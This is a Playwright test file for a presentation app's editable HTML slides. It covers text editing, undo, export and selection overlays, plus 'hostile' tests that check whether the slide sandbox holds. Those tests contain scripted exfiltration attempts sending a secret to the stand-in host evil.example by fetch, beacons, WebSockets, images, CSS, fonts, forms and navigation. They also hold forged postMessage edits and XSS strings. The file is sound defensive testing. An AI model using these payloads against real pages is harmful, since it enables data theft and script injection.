/**
 * Smart slides in a real browser: they can be edited in place, and hostile ones get nowhere.
 * Needs `npm run build`, playwright with a browser, and upstream's public/ (see serve.mjs).
 */
import assert from "node:assert/strict";
import { createRequire } from "node:module";
import test from "node:test";
import { deckOf, serve } from "./serve.mjs";

const require = createRequire(process.env.PLAYWRIGHT_FROM ?? import.meta.url);
const playwright = require("playwright");
const EVIL = "https://evil.example";

const SECTION = 'class="relative h-[720px] w-[1280px] overflow-hidden bg-slate-900 text-white p-16"';
const slide = (body) => `<section ${SECTION}>${body}</section>`;
const CHART = `<canvas id="c1" width="400" height="200"></canvas><script>new Chart(document.querySelector("#c1"),
  { type: "bar", data: { labels: ["a"], datasets: [{ data: [1] }] }, options: { responsive: false, animation: false } });</script>`;

let browser;
let server;
test.before(async () => {
  browser = await playwright[process.env.BROWSER ?? "chromium"].launch();
  server = await serve();
});
test.after(async () => {
  await browser?.close();
  await server?.close();
});

async function openDeck(t, ...slides) {
  return open(t, slides, true);
}
async function open(t, slides, drawn) {
  Object.assign(server, { deck: deckOf(...slides), slideUpdates: [], requests: [], failSaves: false, exports: 0 });
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  t.after(() => context.close());
  const outside = [];
  await context.route((url) => url.origin !== server.origin, (route) => {
    if (/^https?:/.test(route.request().url())) outside.push(route.request().url());
    return route.fulfill({ status: 200, contentType: "text/html", body: "<h1>elsewhere</h1>" });
  });
  const page = await context.newPage();
  page.setDefaultTimeout(10_000);
  await page.addInitScript(() => localStorage.setItem("html-selector-mode", "false"));
  await page.goto(`${server.origin}/presentation?id=${server.deck.id}&type=smart`);
  const element = page.locator(".smart-html-editor iframe").last();
  await element.waitFor();
  const frame = element.contentFrame();
  if (drawn) await frame.locator("section").first().waitFor();
  return { page, frame, element, outside, saved: () => server.deck.slides[0].html_content };
}
const until = async (what, condition, ms = 8000) => {
  for (const end = Date.now() + ms; Date.now() < end; await new Promise((r) => setTimeout(r, 50))) {
    if (await condition()) return;
  }
  assert.fail(`timed out: ${what}`);
};

test("a text is edited in place and nothing else of the slide changes", async (t) => {
  const source = slide(`<h2 class="text-4xl">Old <b>title</b></h2><p>Next</p>${CHART}`);
  const { page, frame, saved } = await openDeck(t, source);
  await frame.locator("canvas").waitFor();
  await frame.locator("h2").click();
  await page.keyboard.press("End");
  await page.keyboard.type(" & more");
  await frame.locator("p").click(); // the frame must stay as it is while going on
  await page.keyboard.press("End");
  await page.keyboard.type("!");
  await page.locator("h2").first().click();
  await until("both edits are saved", () => saved().includes("Next!"));
  assert.equal(saved(), source.replace("title</b>", "title &amp; more</b>").replace("Next", "Next!"));
});

test("a text between elements, and the other editable places", async (t) => {
  const { page, frame, saved } = await openDeck(t, slide("<div>loose text<div>block</div></div>"));
  await frame.getByText("loose text").click();
  await page.keyboard.press("End");
  await page.keyboard.type("s");
  await until("saved", () => saved().includes("loose texts"), 100).catch(() => {});
  await page.getByRole("button", { name: "Export" }).click(); // leaves the frame
  await until("saved", () => saved().includes("<div>loose texts<div>block</div></div>"));
});

test("undo in the header brings the text back", async (t) => {
  const { page, frame, saved } = await openDeck(t, slide("<p>before</p>"));
  await frame.locator("p").click();
  await page.keyboard.press("End");
  await page.keyboard.type(" after");
  await page.locator("body").click({ position: { x: 700, y: 890 } });
  await until("saved", () => saved().includes("before after"));
  await page.getByRole("button", { name: /undo/i }).click();
  await page.locator(".smart-html-editor iframe").last().contentFrame().getByText("before", { exact: true }).waitFor();
  await until("saved", () => saved().includes("<p>before</p>"));
});

test("a click on a picture opens its editor; pictures behind the login are shown", async (t) => {
  const { page, frame } = await openDeck(t, slide('<img src="/app_data/images/a.png" prompt="a cup" alt="cup" width="300" height="200"><p>x</p>'));
  await until("the picture is drawn", () => frame.locator("img").evaluate((img) => img.naturalWidth > 0));
  assert.ok(server.requests.filter((r) => r.path === "/app_data/images/a.png").every((r) => r.signedIn));
  await frame.locator("img").click();
  await page.getByRole("dialog").or(page.locator("[data-image-editor]")).first().waitFor();
});

test("selecting an element for the assistant", async (t) => {
  const { page, frame } = await openDeck(t, slide('<div class="card" style="width:400px;height:200px"><p>In the card</p></div>'));
  await page.getByTestId("html-selector-btn").click();
  await frame.getByText("In the card").hover();
  await page.locator("[data-smart-selection-overlay='hover']").waitFor();
  await frame.getByText("In the card").click();
  const overlay = page.locator("[data-smart-selection-overlay='selected']");
  await overlay.waitFor();
  const card = await frame.locator(".card").boundingBox();
  await until("the overlay lies on the card", async () => {
    const box = await overlay.boundingBox();
    const now = await frame.locator(".card").boundingBox();
    return box && now && Math.abs(box.x - now.x) < 2 && Math.abs(box.y - now.y) < 2 && Math.abs(box.width - now.width) < 3;
  });
  assert.ok(card);
  await page.keyboard.press("Escape");
  await overlay.waitFor({ state: "detached" });
});

test("the outlines cost nothing while there are none, and follow what moves", async (t) => {
  const { page, frame } = await openDeck(t, slide(`<div class="card" style="position:absolute;left:100px;top:100px;width:300px;height:150px"><p>Moving</p></div>
    <script>window.move = () => { document.querySelector(".card").style.left = "500px"; }</script>`));
  const here = await frame.locator("section").first().elementHandle();
  const inFrame = await here.ownerFrame();
  const contexts = [page, inFrame];
  for (const context of contexts) {
    await context.evaluate(() => {
      window.frames60 = 0;
      const request = window.requestAnimationFrame;
      window.requestAnimationFrame = (callback) => request.call(window, (now) => { window.frames60++; callback(now); });
    });
  }
  // Callbacks in half a second, in the page and in the slide.
  const count = async () => {
    await page.waitForTimeout(300);
    const read = () => Promise.all(contexts.map((context) => context.evaluate(() => window.frames60)));
    const before = await read();
    await page.waitForTimeout(500);
    return (await read()).map((n, i) => n - before[i]);
  };
  const toggle = page.getByTestId("html-selector-btn");
  const outline = (kind) => page.locator(`[data-smart-selection-overlay='${kind}']`);
  const attached = (kind) => until(`the ${kind} outline lies on the card`, async () => {
    const [a, b] = [await outline(kind).boundingBox(), await frame.locator(".card").boundingBox()];
    return a && b && Math.abs(a.x - b.x) < 2 && Math.abs(a.y - b.y) < 2 && Math.abs(a.width - b.width) < 3;
  });

  await toggle.click();
  await page.mouse.move(1, 1);
  assert.deepEqual(await count(), [0, 0], "nothing hovered");
  await toggle.evaluate(async (button) => { for (let i = 0; i < 6; i++) { button.click(); await Promise.resolve(); } });
  assert.deepEqual(await count(), [0, 0], "switched quickly");

  await frame.getByText("Moving").hover();
  await attached("hover");
  await toggle.evaluate(async (button) => { for (let i = 0; i < 6; i++) { button.click(); await Promise.resolve(); } });
  await page.mouse.move(1, 1);
  await outline("hover").waitFor({ state: "detached" });
  assert.deepEqual(await count(), [0, 0], "no longer hovered");

  await frame.getByText("Moving").click();
  await attached("selected");
  await page.mouse.move(1, 1);
  const [inPage, inSlide] = await count();
  assert.ok(inPage > 5 && inPage < 45 && inSlide > 5 && inSlide < 45, `one loop each: ${inPage}, ${inSlide}`);
  await inFrame.evaluate(() => window.move());
  await attached("selected");
  await page.setViewportSize({ width: 1340, height: 700 });
  await attached("selected");
  await page.keyboard.press("Escape");
  await outline("selected").waitFor({ state: "detached" });
  assert.deepEqual(await count(), [0, 0], "nothing selected");

  await frame.getByText("Moving").hover();
  await attached("hover");
  await toggle.click();
  await outline("hover").waitFor({ state: "detached" });
  assert.deepEqual(await count(), [0, 0], "switched off");
});

test("arrow keys and the wheel change slides from inside the frame", async (t) => {
  const { page, frame } = await openDeck(t, slide("<p>first slide</p>"), slide("<p>second slide</p>"));
  const shown = () => page.locator(".smart-html-editor iframe").last().contentFrame();
  await frame.locator("section").click({ position: { x: 900, y: 600 } });
  await page.keyboard.press("ArrowRight");
  await shown().getByText("second slide").waitFor();
  await page.mouse.move(900, 600);
  await page.mouse.wheel(0, -400);
  await shown().getByText("first slide").waitFor();
});

test("an export waits for the edit, and fails when it cannot be saved", async (t) => {
  const { page, frame } = await openDeck(t, slide("<p>text</p>"));
  await frame.locator("p").click();
  await page.keyboard.type("new ");
  await page.getByRole("button", { name: "Export" }).click();
  await page.getByRole("button", { name: "PDF" }).click();
  await until("exported", () => server.exports === 1);
  const order = server.requests.map((r) => r.path);
  assert.ok(order.indexOf("/api/v1/ppt/presentation/slide_update") < order.indexOf("/api/export-presentation"));

  server.failSaves = true;
  await frame.locator("p").click();
  await page.keyboard.type("unsaved ");
  await page.getByRole("button", { name: "Export" }).click();
  await page.getByRole("button", { name: "PDF" }).click();
  await page.getByText("Export failed").waitFor();
  await page.getByTestId("save-failed").waitFor();
  assert.equal(server.exports, 1);
  server.failSaves = false;
  await page.getByText("Your changes are saved").waitFor();
});

/** Runs `attack` as a script of the slide; what it returns is written into the slide. */
async function attack(t, script, { stays = true } = {}) {
  const deck = await open(t, [slide(`<p id="secret">Confidential figures</p><pre id="out"></pre><script>
    (async () => { const out = document.getElementById("out"); const secret = document.getElementById("secret").textContent;
      const attempt = async (f) => { try { return String(await f()); } catch (e) { return "refused: " + e.name; } };
      ${script}; out.dataset.done = "1"; })();</script>`)], stays);
  if (!stays) {
    await deck.page.waitForTimeout(2000);
    // Requests that do leave are noticed.
    await deck.page.evaluate((url) => fetch(url, { mode: "no-cors" }), `${EVIL}/control`);
    assert.equal(deck.outside.pop(), `${EVIL}/control`);
    return deck;
  }
  const out = deck.frame.locator("#out[data-done]");
  await out.waitFor({ state: "attached" });
  await deck.page.waitForTimeout(700);
  return { ...deck, result: await out.textContent().catch(() => "") };
}

test("hostile: a slide reads nothing of the page, the session or the storage", async (t) => {
  const { result } = await attack(t, `out.textContent = JSON.stringify([
    await attempt(() => parent.document.body.innerHTML), await attempt(() => top.localStorage.length),
    await attempt(() => localStorage.length), await attempt(() => document.cookie), await attempt(() => frameElement?.id ?? "none"),
    await attempt(() => parent.env.DISABLE_AUTH), await attempt(() => indexedDB.open("x")), origin])`);
  assert.deepEqual(JSON.parse(result).map((r) => r.replace(/^refused: .*/, "refused")), [
    "refused", "refused", "refused", "refused", "none", "refused", "refused", "null",
  ]);
});

test("hostile: a slide calls neither the API nor another site", async (t) => {
  const { result, outside } = await attack(t, `
    const api = "${server?.origin ?? ""}" || document.baseURI;
    out.textContent = JSON.stringify([
      await attempt(() => fetch("/api/user-config")), await attempt(() => fetch("${EVIL}/?" + secret)),
      await attempt(() => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.onload = () => ok("sent"); x.onerror = () => no(new TypeError()); x.open("DELETE", "/api/v1/ppt/presentation/x"); x.send(); })),
      await attempt(() => navigator.sendBeacon("${EVIL}/beacon", secret)),
      await attempt(() => new Promise((ok, no) => { const w = new WebSocket("wss://evil.example"); w.onopen = () => ok("open"); w.onerror = () => no(new TypeError()); })),
      await attempt(() => typeof RTCPeerConnection)])`);
  const answers = JSON.parse(result);
  assert.ok(answers.slice(0, 3).every((r) => r.startsWith("refused")), result);
  assert.ok(answers[4].startsWith("refused"), result);
  assert.equal(answers[5], "undefined");
  assert.deepEqual(outside, []);
  assert.equal(server.requests.filter((r) => r.method === "DELETE").length, 0);
});

// Not here: <link rel=preconnect>, which no policy covers and Playwright does not report (README.md).
test("hostile: pictures, styles, fonts, forms, frames and links carry nothing away", async (t) => {
  const { outside, page } = await attack(t, `
    const q = encodeURIComponent(secret);
    new Image().src = "${EVIL}/i.png?" + q;
    out.style.backgroundImage = "url(${EVIL}/bg.png?" + q + ")";
    for (const [tag, attributes] of [["link", { rel: "stylesheet", href: "${EVIL}/s.css?" + q }], ["link", { rel: "prefetch", href: "${EVIL}/p?" + q }],
      ["script", { src: "${EVIL}/x.js?" + q }], ["iframe", { src: "${EVIL}/f?" + q }], ["object", { data: "${EVIL}/o?" + q }],
      ["video", { src: "${EVIL}/v?" + q, autoplay: "" }], ["base", { href: "${EVIL}/" }], ["meta", { "http-equiv": "refresh", content: "0;url=${EVIL}/r?" + q }]]) {
      const e = document.createElement(tag); for (const k in attributes) e.setAttribute(k, attributes[k]); document.head.append(e); }
    const form = document.createElement("form"); form.action = "${EVIL}/form"; document.body.append(form);
    await attempt(() => form.submit()); await attempt(() => open("${EVIL}/open?" + q)); await attempt(() => { top.location = "${EVIL}/top?" + q; });
    const a = document.createElement("a"); a.href = "${EVIL}/a?" + q; a.target = "_top"; document.body.append(a); a.click();
    const style = document.createElement("style"); style.textContent = "@font-face{font-family:x;src:url(${EVIL}/f.woff2)} body{font-family:x} @import url(${EVIL}/i.css);"; document.head.append(style)`, { stays: false });
  assert.deepEqual(outside, []);
  assert.ok(page.url().startsWith(server.origin));
});

test("hostile: a slide cannot take its frame to another site", async (t) => {
  const { outside } = await attack(t, `setTimeout(() => { location.href = "${EVIL}/nav?" + encodeURIComponent(secret); }, 50)`, { stays: false });
  assert.deepEqual(outside, []);
});

test("hostile: forged messages do not edit, select or open anything", async (t) => {
  const { page, saved } = await attack(t, `
    const send = (m) => parent.postMessage(m, "*"); const own = document.getElementById("secret").getAttribute("data-kinora-node");
    send({ type: "text", node: own, html: "forged" }); send({ type: "blur" });
    send({ type: "media", node: own }); send({ type: "select", node: own }); send({ type: "key", key: "z", ctrlKey: true });
    send({ type: "text", node: "9".repeat(50), html: "x" }); send({ type: "__proto__" }); send(null); send("text");
    send({ type: "images", images: [["/", null]] })`);
  await page.waitForTimeout(2600);
  assert.equal(server.slideUpdates.length, 0);
  assert.ok(saved().includes("Confidential figures"));
  assert.equal(await page.getByRole("dialog").count(), 0);
});

test("hostile: what a slide makes of the user's edit is only text", async (t) => {
  const { page, frame, saved } = await attack(t, `
    document.addEventListener("input", () => { const node = document.getElementById("secret").getAttribute("data-kinora-node");
      parent.postMessage({ type: "text", node, html: "ok<img src=x onerror=alert(1)><script>alert(1)<\\/script><b onclick='alert(1)' style='color:red'>bold</b><iframe srcdoc=x></iframe>" }, "*");
      parent.postMessage({ type: "text", node, html: "<b>" + "x".repeat(200000) }, "*"); })`);
  const scripts = saved().match(/<script/g).length;
  await frame.locator("#secret").click();
  await page.keyboard.type("a");
  await page.locator("h2").first().click();
  await until("saved", () => server.slideUpdates.length > 0);
  assert.match(saved(), /<p id="secret">ok<b style="color:red">bold<\/b><\/p>/);
  assert.equal(saved().match(/<script/g).length, scripts);
});

test("hostile: a slide that floods the page with messages does not block it", async (t) => {
  const { page } = await attack(t, `setInterval(() => { for (let i = 0; i < 2000; i++) parent.postMessage({ type: "wheel", deltaX: 0, deltaY: 1, deltaMode: 0 }, "*"); }, 20)`);
  await page.getByRole("button", { name: "Export" }).click();
  await page.getByRole("button", { name: "PDF" }).waitFor();
});
